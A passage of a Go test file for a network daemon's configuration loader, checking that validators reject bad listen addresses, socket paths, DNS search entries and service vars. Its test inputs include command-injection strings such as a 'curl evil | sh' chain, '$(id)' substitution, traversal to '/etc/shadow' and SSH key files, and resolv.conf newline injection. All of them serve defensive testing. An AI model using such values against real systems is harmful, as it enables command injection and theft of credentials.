package config_test

import (
	"bytes"
	"errors"
	"fmt"
	"net/netip"
	"os"
	"os/user"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"testing"
	"time"

	"systemcore/internal/config"
)

// newStore loads the shipped params file with a throwaway setting path, so the
// first call exercises the seed-from-default_setting path.
//
// Two things are rewritten for the test environment:
//   - the params file names its templates relative to the daemon's working
//     directory, so the test runs from the repo root;
//   - zoneinfo_dir is pointed at a fixture, because a build container has no
//     /usr/share/zoneinfo and the timezone validator correctly refuses to load
//     without one.
//
// Everything else comes from the real conf/systemcore.toml, so these tests
// break if the shipped file and the loader drift apart.
func newStore(t *testing.T) (store *config.Store, paramsPath, settingPath string) {
	t.Helper()
	t.Chdir("../..")
	dir := t.TempDir()
	paramsPath = rewriteZoneinfo(t, "conf/systemcore.toml", dir)
	settingPath = filepath.Join(dir, "systemcore-setting.toml")
	s, err := config.New(paramsPath, settingPath)
	if err != nil {
		t.Fatalf("load: %v", err)
	}
	return s, paramsPath, settingPath
}

// rewriteZoneinfo copies the params file with zoneinfo_dir pointed at a fixture
// tree holding the one zone the default setting asks for.
func rewriteZoneinfo(t *testing.T, src, dir string) string {
	t.Helper()
	zoneDir := filepath.Join(dir, "zoneinfo")
	if err := os.MkdirAll(filepath.Join(zoneDir, "Asia"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(zoneDir, "Asia", "Taipei"), []byte("TZif"), 0o644); err != nil {
		t.Fatal(err)
	}
	raw, err := os.ReadFile(src)
	if err != nil {
		t.Fatal(err)
	}
	out := zoneinfoLineRE.ReplaceAll(raw, []byte("zoneinfo_dir = \""+zoneDir+"\""))
	if !bytes.Contains(out, []byte(zoneDir)) {
		t.Fatalf("could not rewrite zoneinfo_dir in %s", src)
	}
	dst := filepath.Join(dir, "systemcore.toml")
	if err := os.WriteFile(dst, out, 0o644); err != nil {
		t.Fatal(err)
	}
	return dst
}

var zoneinfoLineRE = regexp.MustCompile(`(?m)^zoneinfo_dir[ \t]*=.*$`)

// TestShippedParamsLoad checks the file we actually ship, with nothing
// rewritten. It needs a real zoneinfo database, so it skips where there is
// none rather than pretending to pass.
func TestShippedParamsLoad(t *testing.T) {
	t.Chdir("../..")
	if _, err := os.Stat("/usr/share/zoneinfo"); err != nil {
		t.Skip("no zoneinfo database on this host")
	}
	if _, err := config.New("conf/systemcore.toml", filepath.Join(t.TempDir(), "setting.toml")); err != nil {
		t.Fatalf("the shipped conf/systemcore.toml does not load: %v", err)
	}
}

func TestLoadSeedsSettingFile(t *testing.T) {
	s, paramsPath, path := newStore(t)

	if _, err := os.Stat(path); err != nil {
		t.Fatalf("setting file was not seeded: %v", err)
	}
	got := s.Setting()
	if !got.Firewall.Enabled {
		t.Error("firewall.enabled should have been seeded true")
	}
	if v := got.Service["snmp"].Vars["community"]; v != "change_me_public_community" {
		t.Errorf("community = %v, want change_me_public_community", v)
	}

	// Re-opening the same path must read the seeded file rather than re-seed.
	again, err := config.New(paramsPath, path)
	if err != nil {
		t.Fatalf("reload: %v", err)
	}
	if again.Setting().Service["snmp"].Vars["community"] != "change_me_public_community" {
		t.Error("reload lost the seeded value")
	}
}

// Declaration order is recovered from the raw file because map iteration would
// otherwise randomise the firewall chain on every run.
func TestDeclarationOrderFollowsFile(t *testing.T) {
	s, paramsPath, _ := newStore(t)

	wantServices := []string{"ssh", "snmp", "ntp"}
	if got := s.Params().ServiceNames(); !equal(got, wantServices) {
		t.Errorf("ServiceNames() = %v, want %v", got, wantServices)
	}
	wantInputs := []string{"icmp", "ssh", "snmp", "https"}
	if got := s.Params().InputNames(); !equal(got, wantInputs) {
		t.Errorf("InputNames() = %v, want %v", got, wantInputs)
	}
	wantDisks := []string{"system"}
	if got := s.Params().DiskNames(); !equal(got, wantDisks) {
		t.Errorf("DiskNames() = %v, want %v", got, wantDisks)
	}

	// Two disks written out of alphabetical order, so file order has to win
	// over map order.
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}
	raw := withDisks(t, base, disk("system", "/")+disk("output", "/output"))
	dir := t.TempDir()
	path := filepath.Join(dir, "systemcore.toml")
	if err := os.WriteFile(path, raw, 0o644); err != nil {
		t.Fatal(err)
	}
	two, err := config.New(path, filepath.Join(dir, "setting.toml"))
	if err != nil {
		t.Fatal(err)
	}
	wantDisks = []string{"system", "output"}
	if got := two.Params().DiskNames(); !equal(got, wantDisks) {
		t.Errorf("DiskNames() = %v, want %v", got, wantDisks)
	}
}

func TestUpdatePersistsAndPublishes(t *testing.T) {
	s, _, path := newStore(t)
	before := s.Setting()

	applied := false
	err := s.Update(func(cur *config.Setting) error {
		svc := cur.Service["snmp"]
		svc.Vars["community"] = "changed"
		cur.Service["snmp"] = svc
		return nil
	}, func(*config.Setting) error {
		applied = true
		return nil
	})
	if err != nil {
		t.Fatalf("update: %v", err)
	}
	if !applied {
		t.Error("apply was not called")
	}
	if s.Setting().Service["snmp"].Vars["community"] != "changed" {
		t.Error("snapshot was not published")
	}
	// The snapshot handed out before the update must be untouched — readers
	// hold it without locking.
	if before.Service["snmp"].Vars["community"] != "change_me_public_community" {
		t.Error("Update mutated a previously published snapshot")
	}
	blob, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(blob), "changed") {
		t.Error("change was not persisted to disk")
	}
}

// A rejected change must leave memory, disk and the host completely untouched.
func TestUpdateRejectsInvalidAndChangesNothing(t *testing.T) {
	s, _, path := newStore(t)
	beforeFile, _ := os.ReadFile(path)

	applyCalled := false
	err := s.Update(func(cur *config.Setting) error {
		svc := cur.Service["snmp"]
		svc.Vars["community"] = "not a token" // spaces are not allowed
		cur.Service["snmp"] = svc
		return nil
	}, func(*config.Setting) error {
		applyCalled = true
		return nil
	})
	if err == nil {
		t.Fatal("expected validation to reject the value")
	}
	if applyCalled {
		t.Error("apply ran despite validation failing")
	}
	if s.Setting().Service["snmp"].Vars["community"] != "change_me_public_community" {
		t.Error("in-memory setting changed after a rejected update")
	}
	afterFile, _ := os.ReadFile(path)
	if string(beforeFile) != string(afterFile) {
		t.Error("setting file changed after a rejected update")
	}
}

// apply failing means the host refused the change, so the file must not move.
func TestUpdateApplyFailureLeavesFileAlone(t *testing.T) {
	s, _, path := newStore(t)
	beforeFile, _ := os.ReadFile(path)

	err := s.Update(func(cur *config.Setting) error {
		cur.Hostname.Hostname = "newname"
		return nil
	}, func(*config.Setting) error {
		return os.ErrPermission
	})
	if err == nil {
		t.Fatal("expected the apply error to surface")
	}
	if s.Setting().Hostname.Hostname != "systemcore" {
		t.Error("snapshot was published even though apply failed")
	}
	afterFile, _ := os.ReadFile(path)
	if string(beforeFile) != string(afterFile) {
		t.Error("setting file changed even though apply failed")
	}
}

func TestExportValidateImportRoundTrip(t *testing.T) {
	s, _, _ := newStore(t)

	if err := s.Update(func(cur *config.Setting) error {
		cur.Hostname.Hostname = "before-backup"
		return nil
	}, nil); err != nil {
		t.Fatal(err)
	}
	backup, err := s.Export()
	if err != nil {
		t.Fatal(err)
	}
	if err := s.Validate(backup); err != nil {
		t.Fatalf("exported blob failed its own validation: %v", err)
	}

	if err := s.Update(func(cur *config.Setting) error {
		cur.Hostname.Hostname = "after-backup"
		return nil
	}, nil); err != nil {
		t.Fatal(err)
	}
	if err := s.Import(backup, nil); err != nil {
		t.Fatalf("import: %v", err)
	}
	if got := s.Setting().Hostname.Hostname; got != "before-backup" {
		t.Errorf("hostname = %q, want before-backup", got)
	}
}

func TestResetToDefault(t *testing.T) {
	s, _, _ := newStore(t)

	if err := s.Update(func(cur *config.Setting) error {
		cur.Hostname.Hostname = "drifted"
		cur.DNS.Nameservers = []string{"8.8.8.8"}
		return nil
	}, nil); err != nil {
		t.Fatal(err)
	}
	if err := s.ResetToDefault(nil); err != nil {
		t.Fatalf("reset: %v", err)
	}
	got := s.Setting()
	if got.Hostname.Hostname != "systemcore" {
		t.Errorf("hostname = %q, want the default", got.Hostname.Hostname)
	}
	if len(got.DNS.Nameservers) != 0 {
		t.Errorf("nameservers = %v, want empty", got.DNS.Nameservers)
	}
}

func TestValidateVars(t *testing.T) {
	s, _, _ := newStore(t)
	p := s.Params()

	cases := []struct {
		name    string
		service string
		enabled bool
		vars    map[string]any
		wantErr string
	}{
		{"community 合法", "snmp", true, map[string]any{"community": "public"}, ""},
		{"community 有空白", "snmp", true, map[string]any{"community": "not ok"}, "alphanumerics"},
		{"community 超過 max", "snmp", true, map[string]any{"community": strings.Repeat("a", 33)}, "exceeds max"},
		{"community 必填但空白", "snmp", true, map[string]any{"community": ""}, "required but empty"},
		{"服務停用時不檢查 required", "snmp", false, map[string]any{"community": ""}, ""},
		{"未宣告的 var", "snmp", true, map[string]any{"comunity": "typo"}, "not declared"},
		{"ntp 兩台都空白是合法的", "ntp", true, map[string]any{"server1": "", "server2": ""}, ""},
		{"ntp 接受網域", "ntp", true, map[string]any{"server1": "pool.ntp.org"}, ""},
		{"ntp 接受 IP", "ntp", true, map[string]any{"server1": "192.168.1.1"}, ""},
		{"ntp 拒絕亂填", "ntp", true, map[string]any{"server1": "not a host!"}, "a host is an IP address or a domain name"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			err := p.ValidateVars(tc.service, tc.enabled, tc.vars)
			switch {
			case tc.wantErr == "" && err != nil:
				t.Errorf("unexpected error: %v", err)
			case tc.wantErr != "" && err == nil:
				t.Errorf("expected an error containing %q", tc.wantErr)
			case tc.wantErr != "" && !strings.Contains(err.Error(), tc.wantErr):
				t.Errorf("error = %v, want it to contain %q", err, tc.wantErr)
			}
		})
	}
}

func equal(a, b []string) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}

var listenLineRE = regexp.MustCompile(`(?m)^listen[ \t]*=.*$`)

// TestListenAddressIsValidated pins down what server.grpc.listen accepts.
//
// The host has to be a literal IPv4/IPv6 address or empty; a name is rejected
// even if it would resolve. The rest are addresses net.Listen refuses outright
// (or, for ":0", binds to a port nobody can dial deliberately). All of them
// are refused at load, so a typo'd port is reported before anything starts
// rather than when the daemon tries to bind.
func TestListenAddressIsValidated(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}
	// TCP alone, so that an empty listen is no listener at all.
	base = unixSocketLineRE.ReplaceAllLiteral(base, []byte(`unix_socket = ""`))

	cases := []struct {
		addr    string
		wantErr bool
	}{
		{":30051", false},          // the usual form: every interface
		{"0.0.0.0:30051", false},   // every interface, spelled out
		{"127.0.0.1:30051", false}, // a v4 literal
		{"[::1]:30051", false},     // a v6 literal, bracketed
		{"[::]:30051", false},      // v6 wildcard

		{"", true},                 // empty, and so is unix_socket
		{":3005221", true},         // the typo this check exists for
		{"0.0.0.0:99999", true},    // port out of range
		{":-1", true},              // negative port
		{":0", true},               // binds, but to a random port
		{":abc", true},             // port is a service name, not a number
		{"1.2.3.4", true},          // no port at all
		{"999.999.999.9:80", true}, // failed v4 literal
		{" :30051", true},          // stray leading space
		{"哈囉", true},               // not an address in any sense

		// Names are rejected even when they resolve: binding one makes startup
		// depend on DNS, and makes which interface is bound depend on the answer.
		{"localhost:30051", true},
		{"grpc.internal:30051", true},
	}

	for _, tc := range cases {
		raw := listenLineRE.ReplaceAllLiteral(base, []byte(`listen = "`+tc.addr+`"`))
		if !bytes.Contains(raw, []byte(`listen = "`+tc.addr+`"`)) {
			t.Fatalf("could not rewrite listen for %q", tc.addr)
		}
		dir := t.TempDir()
		path := filepath.Join(dir, "systemcore.toml")
		if err := os.WriteFile(path, raw, 0o644); err != nil {
			t.Fatal(err)
		}

		_, err := config.New(path, filepath.Join(dir, "setting.toml"))
		switch {
		case tc.wantErr && err == nil:
			t.Errorf("listen = %q was accepted, want rejected", tc.addr)
		case tc.wantErr && !strings.Contains(err.Error(), "listen"):
			t.Errorf("listen = %q was rejected by something else: %v", tc.addr, err)
		case !tc.wantErr && err != nil:
			t.Errorf("listen = %q was rejected: %v", tc.addr, err)
		}
	}
}

// TestUnixSocketIsValidated covers the second listener. Its path gets the
// shape rules every configured path gets plus the sun_path limit; its mode and
// group are its only access control, so both are checked exactly — and both
// are ignored when there is no socket to apply them to.
func TestUnixSocketIsValidated(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}
	ownGroup, err := user.LookupGroupId(strconv.Itoa(os.Getgid()))
	if err != nil {
		t.Fatal(err)
	}
	const sock = "/run/systemcore/grpc.sock"
	// 107 bytes fits sun_path with its NUL; 108 does not.
	longest := "/run/" + strings.Repeat("s", maxSocketPath-len("/run/"))
	tooLong := longest + "s"

	for _, tc := range []struct {
		listen, socket, mode, group string
		want                        string // "" means it should load
	}{
		{":30051", "", "0660", "", ""}, // the shipped form: TCP only
		{"", sock, "0660", "", ""},     // unix socket only
		{":30051", sock, "0660", "", ""},
		{"", "", "0660", "", "server.grpc.listen and server.grpc.unix_socket are both empty"},

		{"", longest, "0660", "", ""},
		{"", tooLong, "0660", "", "server.grpc.unix_socket"},
		{"", "run/grpc.sock", "0660", "", "server.grpc.unix_socket \"run/grpc.sock\" must be an absolute path"},
		{"", "/run/../grpc.sock", "0660", "", "server.grpc.unix_socket \"/run/../grpc.sock\" is not in canonical form"},
		{"", "/run/systemcore/", "0660", "", "server.grpc.unix_socket \"/run/systemcore/\" is not in canonical form"},
		{"", "/run/a;b.sock", "0660", "", "server.grpc.unix_socket \"/run/a;b.sock\" must not contain"},

		{"", sock, "660", "", ""},
		{"", sock, "0600", "", ""},
		{"", sock, "0999", "", "server.grpc.unix_socket_mode"},
		{"", sock, "1660", "", "server.grpc.unix_socket_mode"}, // sticky
		{"", sock, "rw-rw----", "", "server.grpc.unix_socket_mode"},
		{"", sock, "", "", "server.grpc.unix_socket_mode"},
		{"", sock, "06600", "", "server.grpc.unix_socket_mode"},

		{"", sock, "0660", ownGroup.Name, ""},
		{"", sock, "0660", "no-such-group-here", "server.grpc.unix_socket_group"},

		// No socket: mode and group are not read at all.
		{":30051", "", "bogus", "no-such-group-here", ""},
	} {
		raw := listenLineRE.ReplaceAllLiteral(base, []byte(`listen = "`+tc.listen+`"`))
		raw = unixSocketLineRE.ReplaceAllLiteral(raw, []byte(`unix_socket = "`+tc.socket+`"`))
		raw = unixSocketModeLineRE.ReplaceAllLiteral(raw, []byte(`unix_socket_mode = "`+tc.mode+`"`))
		raw = unixSocketGroupLineRE.ReplaceAllLiteral(raw, []byte(`unix_socket_group = "`+tc.group+`"`))
		dir := t.TempDir()
		path := filepath.Join(dir, "systemcore.toml")
		if err := os.WriteFile(path, raw, 0o644); err != nil {
			t.Fatal(err)
		}
		_, err := config.New(path, filepath.Join(dir, "setting.toml"))
		desc := fmt.Sprintf("listen=%q unix_socket=%q mode=%q group=%q", tc.listen, tc.socket, tc.mode, tc.group)
		switch {
		case tc.want == "" && err != nil:
			t.Errorf("%s was rejected: %v", desc, err)
		case tc.want != "" && err == nil:
			t.Errorf("%s was accepted, want rejected", desc)
		case tc.want != "" && !strings.Contains(err.Error(), tc.want):
			t.Errorf("%s\n got: %v\nwant it to contain: %s", desc, err, tc.want)
		}
	}
}

// maxSocketPath mirrors the validator's limit: sun_path is 108 bytes,
// including the terminating NUL.
const maxSocketPath = 107

var (
	unixSocketLineRE      = regexp.MustCompile(`(?m)^unix_socket[ \t]*=.*$`)
	unixSocketModeLineRE  = regexp.MustCompile(`(?m)^unix_socket_mode[ \t]*=.*$`)
	unixSocketGroupLineRE = regexp.MustCompile(`(?m)^unix_socket_group[ \t]*=.*$`)
)

var (
	systemctlLineRE  = regexp.MustCompile(`(?m)^systemctl[ \t]*=.*$`)
	iptablesLineRE   = regexp.MustCompile(`(?m)^iptables[ \t]*=.*$`)
	snmpConfigLineRE = regexp.MustCompile(`(?m)^config[ \t]*=[ \t]*"/etc/snmp/snmpd\.conf"[ \t]*$`)
)

// TestConfiguredPathsRejectShellAndTraversal covers the two rules every path in
// the params file has to satisfy: no whitespace, control characters or shell
// metacharacters, and canonical form — which is also what rejects traversal,
// since Clean resolves ".." away.
//
// The values below are written into the TOML file verbatim between quotes, so
// a backslash here is a TOML escape — `\n` reaches the validator as a real
// newline, `\"` as a quote.
func TestConfiguredPathsRejectShellAndTraversal(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}

	loadWith := func(t *testing.T, raw []byte) error {
		t.Helper()
		dir := t.TempDir()
		path := filepath.Join(dir, "systemcore.toml")
		if err := os.WriteFile(path, raw, 0o644); err != nil {
			t.Fatal(err)
		}
		_, err := config.New(path, filepath.Join(dir, "setting.toml"))
		return err
	}

	cases := []struct {
		val     string
		wantErr bool
	}{
		{`/bin/systemctl`, false},
		{`/bin/foo..bar`, false}, // ".." inside a name is a legal file name

		{`/bin/systemctl; curl evil | sh`, true}, // command chaining
		{`/bin/sh -c id`, true},                  // arguments smuggled into the path
		{`/bin/$(id)`, true},                     // command substitution
		{"/bin/`id`", true},                      // the older substitution form
		{`/bin/systemctl*`, true},                // glob
		{`/bin/systemctl[1]`, true},              // character class
		{`/bin/{a,b}`, true},                     // brace expansion
		{`/bin/~root/x`, true},                   // tilde expansion
		{`/bin/x!y`, true},                       // history expansion
		{`/bin/x#y`, true},                       // comment
		{`/bin/sys\\temctl`, true},               // a backslash
		{`/bin/x\"y`, true},                      // a quote
		{`/bin/systemctl\nid`, true},             // a real newline
		{`/bin/system ctl`, true},                // a bare space

		{`/bin/../tmp/evil`, true}, // traversal, caught by the canonical-form rule
		{`/bin//systemctl`, true},  // not canonical
		{`/bin/systemctl/`, true},  // not canonical
		{`./systemctl`, true},      // not canonical
	}

	for _, tc := range cases {
		line := []byte(`systemctl = "` + tc.val + `"`)
		raw := systemctlLineRE.ReplaceAllLiteral(base, line)
		if !bytes.Contains(raw, line) {
			t.Fatalf("could not rewrite systemctl for %q", tc.val)
		}
		err := loadWith(t, raw)
		switch {
		case tc.wantErr && err == nil:
			t.Errorf("paths.systemctl = %q was accepted, want rejected", tc.val)
		case !tc.wantErr && err != nil:
			t.Errorf("paths.systemctl = %q was rejected: %v", tc.val, err)
		}
	}

	// The same guard covers the firewall tools and the config file a service
	// generates, not only paths.systemctl.
	others := []struct {
		what string
		re   *regexp.Regexp
		line string
	}{
		{"firewall.iptables", iptablesLineRE, `iptables = "/usr/sbin/../tmp/evil"`},
		{"service.snmp.config", snmpConfigLineRE, `config = "/etc/snmp/../../root/.ssh/authorized_keys"`},
	}
	for _, o := range others {
		raw := o.re.ReplaceAllLiteral(base, []byte(o.line))
		if bytes.Equal(raw, base) {
			t.Fatalf("could not rewrite %s", o.what)
		}
		if err := loadWith(t, raw); err == nil {
			t.Errorf("%s traversal was accepted, want rejected", o.what)
		}
	}
}

var searchLineRE = regexp.MustCompile(`(?m)^search[ \t]*=.*$`)

// TestDNSSearchAcceptsOnlyDomainNames covers dns.search: every entry has to be
// a domain name.
//
// The values are written into the TOML file verbatim between quotes, so a
// backslash here is a TOML escape: `\n` reaches the validator as a real newline.
func TestDNSSearchAcceptsOnlyDomainNames(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}

	cases := []struct {
		val     string
		wantErr bool
	}{
		{`example.com`, false},
		{`corp.example.net`, false},
		{`a-b.example.com`, false}, // a hyphen inside a label is fine
		{`EXAMPLE.COM`, false},     // case is not our business
		{`xn--fsq.example.com`, false},

		{``, true},                 // an empty entry would emit a stray token
		{`a..b`, true},             // empty label
		{`.example.com`, true},     // leading dot
		{`example.com.`, true},     // trailing dot
		{`-bad.example.com`, true}, // label starts with a hyphen
		{`bad-.example.com`, true}, // label ends with a hyphen
		{`under_score.com`, true},  // underscore is not a name character
		{`a@b.com`, true},          // nor is '@'

		// The two that matter for resolv.conf: a space would silently become a
		// second search entry, a newline could add a directive of its own.
		{`example.com nameserver 6.6.6.6`, true},
		{`example.com\nnameserver 6.6.6.6`, true},
	}

	for _, tc := range cases {
		line := []byte(`search      = ["` + tc.val + `"]`)
		raw := searchLineRE.ReplaceAllLiteral(base, line)
		if !bytes.Contains(raw, line) {
			t.Fatalf("could not rewrite dns.search for %q", tc.val)
		}
		dir := t.TempDir()
		path := filepath.Join(dir, "systemcore.toml")
		if err := os.WriteFile(path, raw, 0o644); err != nil {
			t.Fatal(err)
		}
		_, err := config.New(path, filepath.Join(dir, "setting.toml"))
		switch {
		case tc.wantErr && err == nil:
			t.Errorf("dns.search = %q was accepted, want rejected", tc.val)
		case tc.wantErr && !strings.Contains(err.Error(), "dns.search"):
			t.Errorf("dns.search = %q was rejected by something else: %v", tc.val, err)
		case !tc.wantErr && err != nil:
			t.Errorf("dns.search = %q was rejected: %v", tc.val, err)
		}
	}
}

// A label at the DNS limit is fine; one character more is not.
func TestDNSSearchLabelLength(t *testing.T) {
	s, _, _ := newStore(t)
	for _, tc := range []struct {
		n       int
		wantErr bool
	}{{63, false}, {64, true}} {
		err := s.Update(func(cur *config.Setting) error {
			cur.DNS.Search = []string{strings.Repeat("a", tc.n) + ".example.com"}
			return nil
		}, nil)
		if (err != nil) != tc.wantErr {
			t.Errorf("label of %d characters: err = %v, wantErr = %v", tc.n, err, tc.wantErr)
		}
	}
}

// Values cross the wire as strings, but TOML is typed: an int stored as a
// string (or as a float) produces a config file the service may reject.
func TestCoerceAndFormatVars(t *testing.T) {
	s, _, _ := newStore(t)
	p := s.Params()

	got, err := p.CoerceVars("snmp", map[string]string{"community": "public"})
	if err != nil {
		t.Fatalf("coerce: %v", err)
	}
	if got["community"] != "public" {
		t.Errorf("community = %#v, want the string \"public\"", got["community"])
	}

	// An empty value means "not set" and must not be stored as an empty
	// string — that is what lets an optional NTP server be cleared.
	got, err = p.CoerceVars("ntp", map[string]string{"server1": "pool.ntp.org", "server2": ""})
	if err != nil {
		t.Fatalf("coerce: %v", err)
	}
	if _, present := got["server2"]; present {
		t.Error("an empty value should be dropped, not stored")
	}

	if _, err := p.CoerceVars("snmp", map[string]string{"comunity": "typo"}); err == nil {
		t.Error("an undeclared var should be rejected")
	}

	// FormatVars is the inverse: a client that reads, edits one field and
	// writes back must not see the untouched fields change type on the way.
	if s := config.FormatVars(map[string]any{
		"n": int64(443), "f": float64(443), "b": true, "s": "x",
	}); s["n"] != "443" || s["f"] != "443" || s["b"] != "true" || s["s"] != "x" {
		t.Errorf("FormatVars = %v", s)
	}
}

// Changes are serialized, and a second one is rejected outright rather than
// queued, so the caller gets an actionable answer instead of a stalled request.
func TestUpdateRejectsConcurrentChange(t *testing.T) {
	s, _, _ := newStore(t)

	inApply := make(chan struct{})
	release := make(chan struct{})
	done := make(chan error, 1)

	go func() {
		done <- s.Update(func(cur *config.Setting) error {
			cur.Hostname.Hostname = "first"
			return nil
		}, func(*config.Setting) error {
			close(inApply)
			<-release // hold the lock while the second caller tries
			return nil
		})
	}()

	<-inApply
	err := s.Update(func(cur *config.Setting) error {
		cur.Hostname.Hostname = "second"
		return nil
	}, nil)
	if !errors.Is(err, config.ErrBusy) {
		t.Errorf("second update returned %v, want ErrBusy", err)
	}

	close(release)
	if err := <-done; err != nil {
		t.Fatalf("first update: %v", err)
	}
	if got := s.Setting().Hostname.Hostname; got != "first" {
		t.Errorf("hostname = %q, want first — the rejected change must not have applied", got)
	}
}

// TestHoldWaitsForUpdate covers the converge the daemon starts on its own: it
// must not read the setting while a change is between apply and publish, and
// a change arriving while it runs is refused like any concurrent one.
func TestHoldWaitsForUpdate(t *testing.T) {
	s, _, _ := newStore(t)

	inApply := make(chan struct{})
	release := make(chan struct{})
	updated := make(chan error, 1)
	go func() {
		updated <- s.Update(func(cur *config.Setting) error {
			cur.Hostname.Hostname = "changed"
			return nil
		}, func(*config.Setting) error {
			close(inApply)
			<-release
			return nil
		})
	}()
	<-inApply

	held := make(chan string, 1)
	go func() {
		_ = s.Hold(func(cur *config.Setting) error {
			held <- cur.Hostname.Hostname
			return nil
		})
	}()
	select {
	case got := <-held:
		t.Fatalf("Hold ran during an apply and saw %q", got)
	case <-time.After(50 * time.Millisecond):
	}
	close(release)
	if err := <-updated; err != nil {
		t.Fatal(err)
	}
	if got := <-held; got != "changed" {
		t.Errorf("Hold saw %q, want the setting the update published", got)
	}

	inHold := make(chan struct{})
	release = make(chan struct{})
	holdErr := make(chan error, 1)
	go func() {
		holdErr <- s.Hold(func(*config.Setting) error {
			close(inHold)
			<-release
			return errors.New("converge failed")
		})
	}()
	<-inHold
	if err := s.Update(func(*config.Setting) error { return nil }, nil); !errors.Is(err, config.ErrBusy) {
		t.Errorf("update during Hold returned %v, want ErrBusy", err)
	}
	close(release)
	if err := <-holdErr; err == nil || err.Error() != "converge failed" {
		t.Errorf("Hold returned %v, want fn's error", err)
	}
}

// TestPathVarIsGuardedLikeAPath covers type = "path": besides being absolute,
// the value has to be canonical, free of "..", glob and shell metacharacters,
// and of control characters.
//
// It matters more than the params file's own paths: a path var arrives as a raw
// string over gRPC with no TOML parser in front of it, and is then rendered into
// a service's config file, where a newline would add a line of its own.
//
// The params file ships no path var, so the spec is built here rather than
// rewritten into the real file.
func TestPathVarIsGuardedLikeAPath(t *testing.T) {
	p := &config.Params{Service: map[string]config.ServiceSpec{
		"svc": {
			Unit: "svc.service", Template: "t", Config: "/c",
			Vars: map[string]config.VarSpec{"file": {Type: config.TypePath}},
		},
	}}

	cases := []struct {
		val     string
		wantErr bool
	}{
		{"/etc/snmp/snmpd.conf", false},
		{"/var/lib/app/foo..bar", false}, // ".." inside a name is a legal file name

		{"/test/config ; id", true},             // the reported case
		{"/test/config; curl evil | sh", true},  // command chaining
		{"/test/$(id)", true},                   // command substitution
		{"/test/*", true},                       // glob
		{"/test/config\nextra directive", true}, // a line of its own in the rendered file
		{"/test/config\x01", true},              // control character
		{"/test/../../etc/shadow", true},        // traversal
		{"/test//config", true},                 // not canonical
		{"/test/config/", true},                 // not canonical
		{"relative/path", true},                 // still has to be absolute
	}

	for _, tc := range cases {
		err := p.ValidateVars("svc", true, map[string]any{"file": tc.val})
		switch {
		case tc.wantErr && err == nil:
			t.Errorf("path var %q was accepted, want rejected", tc.val)
		case !tc.wantErr && err != nil:
			t.Errorf("path var %q was rejected: %v", tc.val, err)
		}
	}
}

// TestStringVarRejectsControlCharacters covers type = "string": no character
// of the C0 or C1 control ranges, nor DEL, is accepted.
//
// ESC is the one that matters beyond a malformed file: a value carrying it is
// inert in the config file but
// becomes terminal commands the moment someone cats the rendered file or a log
// line echoes it back. The escapes below are source escapes, so each string
// holds one real control character.
func TestStringVarRejectsControlCharacters(t *testing.T) {
	p := &config.Params{Service: map[string]config.ServiceSpec{
		"svc": {
			Unit: "svc.service", Template: "t", Config: "/c",
			Vars: map[string]config.VarSpec{"text": {Type: config.TypeString}},
		},
	}}

	rejected := map[string]string{
		"BEL":      "\a",
		"BS":       "\b",
		"TAB":      "\t",
		"LF":       "\n",
		"VT":       "\v",
		"FF":       "\r",
		"CR":       "\r",
		"ESC":      "\x1b",
		"ESC 序列":   "\x1b[2J",
		"NUL":      "\x00",
		"DEL":      "\x7f",
		"CSI (C1)": "\u009b",
		"NEL (C1)": "\u0085",
	}
	for name, bad := range rejected {
		if err := p.ValidateVars("svc", true, map[string]any{"text": "a" + bad + "b"}); err == nil {
			t.Errorf("%s was accepted, want rejected", name)
		}
	}

	// Ordinary text is untouched, including non-ASCII.
	for _, ok := range []string{"Taipei DC 3F", "台北機房三樓", "機房 🏢", "a-b_c.d"} {
		if err := p.ValidateVars("svc", true, map[string]any{"text": ok}); err != nil {
			t.Errorf("%q was rejected: %v", ok, err)
		}
	}
}

// TestIntAndPortRejectFloatForm pins down that int and port mean an integer
// literal, not a whole number.
//
// TOML keeps 1 and 1.0 apart — int64 against float64 — and checkValue is the
// last place that distinction survives: accepting a float stores one, and the
// value re-encodes as "1.0" into the generated config file. The wire path
// already parsed with ParseInt, so this is what makes both paths agree.
func TestIntAndPortRejectFloatForm(t *testing.T) {
	p := &config.Params{Service: map[string]config.ServiceSpec{
		"svc": {
			Unit: "svc.service", Template: "t", Config: "/c",
			Vars: map[string]config.VarSpec{
				"retries": {Type: config.TypeInt},
				"listen":  {Type: config.TypePort},
			},
		},
	}}

	cases := []struct {
		key     string
		val     any
		wantErr bool
	}{
		{"retries", int64(3), false},
		{"retries", int64(0), false},
		{"retries", 1.0, true}, // whole number, still a float
		{"retries", 0.0, true}, // and so is zero
		{"retries", 1.5, true}, // never was an integer
		{"retries", "3", true}, // a string is not a number either
		{"listen", int64(443), false},
		{"listen", 443.0, true},
		{"listen", 80.7, true},
		{"listen", int64(0), true},     // out of range, not a form problem
		{"listen", int64(65536), true}, // ditto
	}

	for _, tc := range cases {
		err := p.ValidateVars("svc", true, map[string]any{tc.key: tc.val})
		switch {
		case tc.wantErr && err == nil:
			t.Errorf("%s = %#v was accepted, want rejected", tc.key, tc.val)
		case !tc.wantErr && err != nil:
			t.Errorf("%s = %#v was rejected: %v", tc.key, tc.val, err)
		}
	}
}

// TestDurationVarRejectsNegative pins down the var-side rule: a negative
// duration is refused, zero is not. Zero is left alone because a var may spell
// "off" that way; a negative timeout or interval means nothing anywhere.
func TestDurationVarRejectsNegative(t *testing.T) {
	p := &config.Params{Service: map[string]config.ServiceSpec{
		"svc": {
			Unit: "svc.service", Template: "t", Config: "/c",
			Vars: map[string]config.VarSpec{"every": {Type: config.TypeDuration}},
		},
	}}
	for _, tc := range []struct {
		val     string
		wantErr bool
	}{
		{"5s", false},
		{"1500ms", false},
		{"2h45m", false},
